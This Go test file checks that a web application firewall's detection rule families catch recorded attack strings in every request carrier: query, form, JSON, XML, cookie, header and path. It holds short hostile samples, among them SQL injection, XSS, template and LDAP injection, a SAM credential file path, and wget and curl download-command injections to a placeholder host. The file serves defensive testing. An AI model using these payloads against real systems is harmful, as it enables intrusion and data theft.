package app

import (
	"encoding/json"
	"net/http"
	"net/netip"
	"net/url"
	"os"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"testing"
)

// Carrier coverage walk. Every detection family in rules/community/detections
// walks its recorded attacks over every request carrier the engine offers
// (query, form field, JSON value and name, multipart field, plain text body,
// XML element text, XML attribute, cookie, header, path). The walk asserts two
// directions:
//
//   - a carrier the family reads must make one of the family's rules match;
//   - a carrier the family does not read is recorded in the family's entry
//     with its reason, and no family rule may match it there.
//
// The recorded reasons are the one table of carriers a family does not read.
// A family file without an entry fails the walk, so a new family records its
// carrier coverage in the same place it lands.
//
// Carriers that percent-encode on the wire (query, form, cookie, header, path)
// carry the attack percent-encoded, the spelling a client sends; the rules'
// urlDecodeUni transform decodes them for matching. Carriers with their own
// escaping (JSON, XML) carry the attack escaped per that format, which the
// engine resolves before the rules run. An attack that anchors on a line
// break is sent behind every line-start spelling of the mail-command
// family's line-start vocabulary, so a family rule must read the line start
// the same way in each of them.
const (
	carrierWalkDetections = "../../rules/community/detections/"
	carrierWalkBoundary   = "carrierwalkboundary"
)

// carrierWalkXMLText escapes an attack for XML element text.
func carrierWalkXMLText(payload string) string {
	return strings.NewReplacer("&", "&amp;", "<", "&lt;", ">", "&gt;").Replace(payload)
}

// carrierWalkXMLAttr escapes an attack for a double-quoted XML attribute.
func carrierWalkXMLAttr(payload string) string {
	return strings.NewReplacer("&", "&amp;", "<", "&lt;", ">", "&gt;", `"`, "&quot;", "\n", "&#10;", "\r", "&#13;", "\t", "&#9;").Replace(payload)
}

// carrierWalkJSONString quotes an attack as a JSON string.
func carrierWalkJSONString(payload string) string {
	raw, e := json.Marshal(payload)
	if e != nil {
		panic("carrier walk: JSON marshal of a string failed: " + e.Error())
	}
	return string(raw)
}

// carrierWalkCarriers lists every carrier the engine offers, in one order.
// A carrier whose format cannot spell a line start names the line-start
// spellings it can carry.
var carrierWalkCarriers = []struct {
	name       string
	build      func(string) *http.Request
	lineStarts []string
}{
	{"query", func(payload string) *http.Request {
		return decodeRequest(http.MethodGet, "/walk?d="+url.QueryEscape(payload), "", "", nil)
	}, nil},
	{"form", func(payload string) *http.Request {
		return decodeRequest(http.MethodPost, "/walk", "application/x-www-form-urlencoded", "d="+url.QueryEscape(payload), nil)
	}, nil},
	{"json-value", func(payload string) *http.Request {
		return decodeRequest(http.MethodPost, "/walk", "application/json", `{"d":`+carrierWalkJSONString(payload)+`}`, nil)
	}, nil},
	{"json-name", func(payload string) *http.Request {
		return decodeRequest(http.MethodPost, "/walk", "application/json", `{`+carrierWalkJSONString(payload)+`:"v"}`, nil)
	}, nil},
	{"multipart", func(payload string) *http.Request {
		body := "--" + carrierWalkBoundary + "\r\nContent-Disposition: form-data; name=\"d\"\r\n\r\n" + payload + "\r\n--" + carrierWalkBoundary + "--\r\n"
		return decodeRequest(http.MethodPost, "/walk", "multipart/form-data; boundary="+carrierWalkBoundary, body, nil)
	}, nil},
	{"text-body", func(payload string) *http.Request {
		return decodeRequest(http.MethodPost, "/walk", "text/plain", payload, nil)
	}, nil},
	{"xml-text", func(payload string) *http.Request {
		return decodeRequest(http.MethodPost, "/walk", "application/xml", "<r><t>"+carrierWalkXMLText(payload)+"</t></r>", nil)
	}, carrierWalkXMLLineStarts},
	{"xml-attr", func(payload string) *http.Request {
		return decodeRequest(http.MethodPost, "/walk", "application/xml", `<r t="`+carrierWalkXMLAttr(payload)+`"/>`, nil)
	}, carrierWalkXMLLineStarts},
	{"cookie", func(payload string) *http.Request {
		return decodeRequest(http.MethodGet, "/walk", "", "", map[string]string{"Cookie": "tpl=" + url.QueryEscape(payload)})
	}, nil},
	{"header", func(payload string) *http.Request {
		return decodeRequest(http.MethodGet, "/walk", "", "", map[string]string{"X-Walk": url.QueryEscape(payload)})
	}, nil},
	{"path", func(payload string) *http.Request {
		return decodeRequest(http.MethodGet, "/walk/"+url.PathEscape(payload), "", "", nil)
	}, nil},
}

// carrierWalkReasons records why a family may not read a carrier class. The
// walk pins the table's two directions, so a widening that makes a family
// read a carrier recorded here fails until the entry is updated.
const (
	carrierWalkNoCookie = "the family's rules carry no cookie collection (no REQUEST_COOKIES or REQUEST_HEADERS:cookie target)"
	carrierWalkNoXML    = "the family's rules carry no XML collections (no XML:/* or XML://@* target); a parsed XML body lands only there"
)

// carrierWalkFamily records one family's attacks and the carriers it does not
// read, keyed by carrier name with the reason.
type carrierWalkFamily struct {
	attacks []string
	unread  map[string]string
}

// carrierWalkFamilies holds one entry per file in rules/community/detections.
// The attack strings are the family's own recorded attacks from the held-out
// sets and the rule comments.
var carrierWalkFamilies = map[string]carrierWalkFamily{
	"code-exec":                      {attacks: []string{`!!python/object/apply:os.system`}, unread: map[string]string{"cookie": carrierWalkNoCookie, "xml-attr": carrierWalkNoXML, "xml-text": carrierWalkNoXML}},
	"code-span-commands":             {attacks: []string{"`id`"}},
	"download-commands":              {attacks: []string{`; wget http://example.com/x`}, unread: map[string]string{"cookie": carrierWalkNoCookie, "xml-attr": carrierWalkNoXML, "xml-text": carrierWalkNoXML}},
	"format-specifier-runs":          {attacks: []string{`note: %n%n%n overflow`}},
	"header-injection-unicode":       {attacks: []string{"\u560dSet-Cookie:***"}, unread: map[string]string{"cookie": carrierWalkNoCookie, "xml-attr": carrierWalkNoXML, "xml-text": carrierWalkNoXML}},
	"homoglyph-hosts":                {attacks: []string{"http://\u24d0\u24d8\u24d0\u24d8.example.com"}},
	"ldap-filters":                   {attacks: []string{`*)(uid=*)`}, unread: map[string]string{"cookie": carrierWalkNoCookie, "xml-attr": carrierWalkNoXML, "xml-text": carrierWalkNoXML}},
	"line-statements":                {attacks: []string{`1; drop table users`}},
	"mail-commands":                  {attacks: []string{"\nRCPT TO: list@example.com\n", "\nQUIT\n"}, unread: map[string]string{"cookie": carrierWalkNoCookie}},
	"modern-xss":                     {attacks: []string{`alert?.(document?.domain)`}, unread: map[string]string{"cookie": carrierWalkNoCookie, "xml-attr": carrierWalkNoXML, "xml-text": carrierWalkNoXML}},
	"nosql-operators":                {attacks: []string{`[$gt]`}, unread: map[string]string{"cookie": carrierWalkNoCookie, "xml-attr": carrierWalkNoXML, "xml-text": carrierWalkNoXML}},
	"nosql-server-js":                {attacks: []string{`x||this.password!=1`}, unread: map[string]string{"cookie": carrierWalkNoCookie, "xml-attr": carrierWalkNoXML, "xml-text": carrierWalkNoXML}},
	"number-statements":              {attacks: []string{`foo 1 drop table if exists users`}},
	"oast-callback-services":         {attacks: []string{`https://madeuplabel0123456789abcdef.webhook.site/token`}},
	"oast-callbacks":                 {attacks: []string{`http://lmbmadeuplabel0123456789abcdef0123456789.burpcollaborator.net/`}},
	"path-traversal":                 {attacks: []string{`\\fileserver\c$\windows\system32\config\sam`}, unread: map[string]string{"cookie": carrierWalkNoCookie, "xml-attr": carrierWalkNoXML, "xml-text": carrierWalkNoXML}},
	"semicolon-statements":           {attacks: []string{`1; grant file on db.* to u`}},
	"shell-commands":                 {attacks: []string{`x|getent hosts probe.example.com`}, unread: map[string]string{"cookie": carrierWalkNoCookie, "xml-attr": carrierWalkNoXML, "xml-text": carrierWalkNoXML}},
	"sql-comments":                   {attacks: []string{`admin'-- `}},
	"sql-spaced-terminator-comments": {attacks: []string{`admin'); --`}},
	"sql-terminator-comments":        {attacks: []string{`admin';-- `}},
	"tag-split-handlers":             {attacks: []string{`o<x>nfocus=alert(1)`}, unread: map[string]string{"cookie": carrierWalkNoCookie, "xml-attr": carrierWalkNoXML, "xml-text": carrierWalkNoXML}},
	"template-injection":             {attacks: []string{`{{7*7}}`}, unread: map[string]string{"cookie": carrierWalkNoCookie, "xml-attr": carrierWalkNoXML, "xml-text": carrierWalkNoXML}},
	"value-start-commands":           {attacks: []string{`curl http://example.com/a`}},
	"xss-method-invocation":          {attacks: []string{`self.alert.call(self,document.domain)`}, unread: map[string]string{"cookie": carrierWalkNoCookie}},
}

// carrierWalkRuleID matches the id field of a SecRule action list.
var carrierWalkRuleID = regexp.MustCompile(`"id:(\d+),`)

// carrierWalkLineStartSpellings returns every line-start spelling the walk
// sends a line-anchored attack behind, built from the mail-command family's
// line-start vocabulary (mailLineSeparators): every line separator of the
// vocabulary, each plain and each followed by horizontal white space, keeping
// only the spellings keep accepts.
func carrierWalkLineStartSpellings(keep func(string) bool) []string {
	spellings := make([]string, 0, len(mailLineSeparators)*3)
	for _, kind := range mailLineSeparators {
		for _, lineStart := range []string{kind.separator, kind.separator + " ", kind.separator + "	"} {
			if keep(lineStart) {
				spellings = append(spellings, lineStart)
			}
		}
	}
	return spellings
}

// carrierWalkXMLLineStart reports whether an XML body can carry a line-start
// spelling: XML 1.0 admits no vertical tab and no form feed, literal or
// referenced, so the engine's XML parse refuses a body carrying one and no
// family reads the value there.
func carrierWalkXMLLineStart(lineStart string) bool {
	return !strings.ContainsAny(lineStart, "\x0b\x0c")
}

var (
	carrierWalkLineStarts    = carrierWalkLineStartSpellings(func(string) bool { return true })
	carrierWalkXMLLineStarts = carrierWalkLineStartSpellings(carrierWalkXMLLineStart)
)

// carrierWalkSpellings returns the attack and, when it anchors on a line
// break, the same attack with the line start spelled every given way.
func carrierWalkSpellings(attack string, lineStarts []string) []string {
	if !strings.Contains(attack, "\n") {
		return []string{attack}
	}
	normalized := strings.ReplaceAll(attack, "\r\n", "\n")
	spelled := make([]string, 0, len(lineStarts))
	for _, lineStart := range lineStarts {
		spelled = append(spelled, strings.ReplaceAll(normalized, "\n", lineStart))
	}
	return spelled
}

// carrierWalkFamilyRuleIDs parses the rule ids a family file declares.
func carrierWalkFamilyRuleIDs(t *testing.T, name string) []int {
	t.Helper()
	raw, e := os.ReadFile(carrierWalkDetections + name + ".conf")
	if e != nil {
		t.Fatalf("read family file: %v", e)
	}
	var ids []int
	for _, match := range carrierWalkRuleID.FindAllStringSubmatch(string(raw), -1) {
		id, e := strconv.Atoi(match[1])
		if e != nil {
			t.Fatalf("family %s: rule id %q does not parse", name, match[1])
		}
		ids = append(ids, id)
	}
	if len(ids) == 0 {
		t.Fatalf("family %s: no rule ids found", name)
	}
	return ids
}

// carrierWalkFiles lists every family file stem in the detections directory.
func carrierWalkFiles(t *testing.T) []string {
	t.Helper()
	entries, e := os.ReadDir(carrierWalkDetections)
	if e != nil {
		t.Fatalf("read detections directory: %v", e)
	}
	var names []string
	for _, entry := range entries {
		if strings.HasSuffix(entry.Name(), ".conf") {
			names = append(names, strings.TrimSuffix(entry.Name(), ".conf"))
		}
	}
	sort.Strings(names)
	return names
}

// TestDetectionPackCarrierWalk walks every detection family's recorded
// attacks over every request carrier and pins the family's carrier coverage
// in both directions against the recorded table.
func TestDetectionPackCarrierWalk(t *testing.T) {
	a, runtime, options := packRuntime(t)
	ip := netip.MustParseAddr("203.0.113.4")
	names := carrierWalkFiles(t)
	for _, name := range names {
		entry, recorded := carrierWalkFamilies[name]
		if !recorded {
			t.Errorf("family %s: no carrier-walk entry; record its attacks and the carriers it does not read", name)
			continue
		}
		t.Run(name, func(t *testing.T) {
			ids := carrierWalkFamilyRuleIDs(t, name)
			known := map[string]bool{}
			for _, carrier := range carrierWalkCarriers {
				known[carrier.name] = true
			}
			for carrier, reason := range entry.unread {
				if !known[carrier] {
					t.Errorf("unknown carrier %q recorded as unread", carrier)
				}
				if strings.TrimSpace(reason) == "" {
					t.Errorf("carrier %q recorded as unread without a reason", carrier)
				}
			}
			for _, attack := range entry.attacks {
				for _, carrier := range carrierWalkCarriers {
					lineStarts := carrierWalkLineStarts
					if carrier.lineStarts != nil {
						lineStarts = carrier.lineStarts
					}
					for _, spelled := range carrierWalkSpellings(attack, lineStarts) {
						request := carrier.build(spelled)
						result, _, _ := a.inspectManaged(runtime, options, request, ip)
						// A forwarded request keeps its inspection reservation
						// until its body is closed; the walk closes every
						// request the way a forwarded request does.
						if e := request.Body.Close(); e != nil {
							t.Error(e)
						}
						fired := 0
						for _, id := range result.RuleIDs {
							for _, familyID := range ids {
								if id == familyID {
									fired = id
								}
							}
						}
						if reason, unread := entry.unread[carrier.name]; unread {
							if fired != 0 {
								t.Errorf("attack %q in carrier %s matched rule %d although the entry records the carrier as not read (%s); update the entry or narrow the target list", spelled, carrier.name, fired, reason)
							}
							continue
						}
						if fired == 0 {
							t.Errorf("family does not read carrier %s for attack %q (rules matched: %v); widen the family's target list or record the carrier in the entry with its reason", carrier.name, spelled, result.RuleIDs)
						}
					}
				}
			}
		})
	}
	// An entry naming no family file is a table row about nothing.
	files := map[string]bool{}
	for _, name := range names {
		files[name] = true
	}
	entryNames := make([]string, 0, len(carrierWalkFamilies))
	for name := range carrierWalkFamilies {
		entryNames = append(entryNames, name)
	}
	sort.Strings(entryNames)
	for _, name := range entryNames {
		if !files[name] {
			t.Errorf("carrier-walk entry %s names no family file", name)
		}
	}
}
